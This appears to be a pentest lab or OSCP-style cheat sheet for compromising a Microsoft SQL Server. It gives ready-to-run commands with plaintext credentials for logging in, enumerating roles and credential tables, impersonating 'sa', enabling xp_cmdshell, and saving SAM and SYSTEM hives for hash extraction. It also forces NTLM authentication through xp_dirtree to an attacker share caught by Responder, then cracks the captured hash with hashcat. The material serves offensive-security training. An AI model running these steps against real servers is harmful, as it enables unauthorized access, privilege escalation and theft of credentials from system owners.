
```
 impacket-mssqlclient -port 1433 oscp.exam/svc_sql:SQLPowerHouse333@172.16.105.202 -window
```

```
mssqlclient.py -p 1433 PublicUser@10.129.228.253
```


**1️⃣ Connect to SQL Server (MSSQL)** Since `PublicUser` is a **SQL Authentication**  user, we can connect using `mssqlclient.py` from **Impacket** :

```bash
mssqlclient.py -p 1433 PublicUser@10.129.228.253 -windows-auth
```
If `-windows-auth` fails, remove it:

```bash
mssqlclient.py -p 1433 PublicUser@10.129.228.253 -password GuestUserCantWrite1
```
Alternatively, using **sqsh** :

```bash
sqsh -S 10.129.228.253 -U PublicUser -P GuestUserCantWrite1
```
Or via **SQLCMD** :

```bash
sqlcmd -S 10.129.228.253 -U PublicUser -P GuestUserCantWrite1
```


---

**2️⃣ Check User Permissions** 
Once inside the MSSQL shell, check the user's privileges:


```sql
SELECT user_name();
SELECT IS_SRVROLEMEMBER ('sysadmin');
SELECT IS_SRVROLEMEMBER ('db_owner');
SELECT IS_SRVROLEMEMBER ('db_datareader');
SELECT IS_SRVROLEMEMBER ('db_datawriter');
```
If `sysadmin` or `db_owner` returns `1`, you have **high privileges** .

---

**3️⃣ Enumerate Databases** 

```sql
SELECT name FROM master.sys.databases;
```

Switch to a database:


```sql
USE <database_name>;
```

List tables:


```sql
SELECT table_name FROM information_schema.tables;
```

Check for users:


```sql
SELECT name FROM sys.sql_logins;
```
Check for **passwords** :

```sql
SELECT * FROM users;
SELECT * FROM logins;
SELECT * FROM credentials;
```


---

**4️⃣ Try Privilege Escalation** If `PublicUser` has **low privileges** , check for **impersonation** :

```sql
SELECT name, is_disabled FROM sys.sql_logins WHERE is_disabled = 0;
```

Try impersonating a higher-privileged user:


```sql
EXECUTE AS LOGIN = 'sa';
SELECT user_name();
```
If impersonation works, you now have **sysadmin**  privileges!

---

**5️⃣ Enable xp_cmdshell (OS Command Execution)** If you can enable `xp_cmdshell`, you can execute **Windows commands** .Enable `xp_cmdshell`:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Run Windows commands:


```sql
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'net user';
EXEC xp_cmdshell 'ipconfig';
```
If `whoami` returns `NT AUTHORITY\SYSTEM`, you have **full SYSTEM access** !

---

**6️⃣ Dump Windows Hashes** If you have **SYSTEM access** , dump the SAM hashes:

```sql
EXEC xp_cmdshell 'reg save HKLM\SAM C:\sam.save';
EXEC xp_cmdshell 'reg save HKLM\SYSTEM C:\system.save';
```
Then download them using SMB and extract hashes with **secretsdump** :

```bash
secretsdump.py -sam sam.save -system system.save LOCAL
```

### 🔑 Alternative: Use `xp_dirtree` to Extract NTLM Hashes**
If `xp_cmdshell` is blocked, we can **force the server to send NTLM credentials to us** .

**1️⃣ Start Responder on Your Machine** 

```bash
sudo responder -I tun0
```

**2️⃣ Force NTLM Authentication** 
Run this SQL query:


```sql
EXEC xp_dirtree '\\10.10.14.1\share';
```
This will make the server **authenticate to your attacking machine** , leaking **NTLM hashes** .**3️⃣ Crack the NTLM Hash** 
Once you capture the NTLM hash in Responder, crack it with:


```bash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```


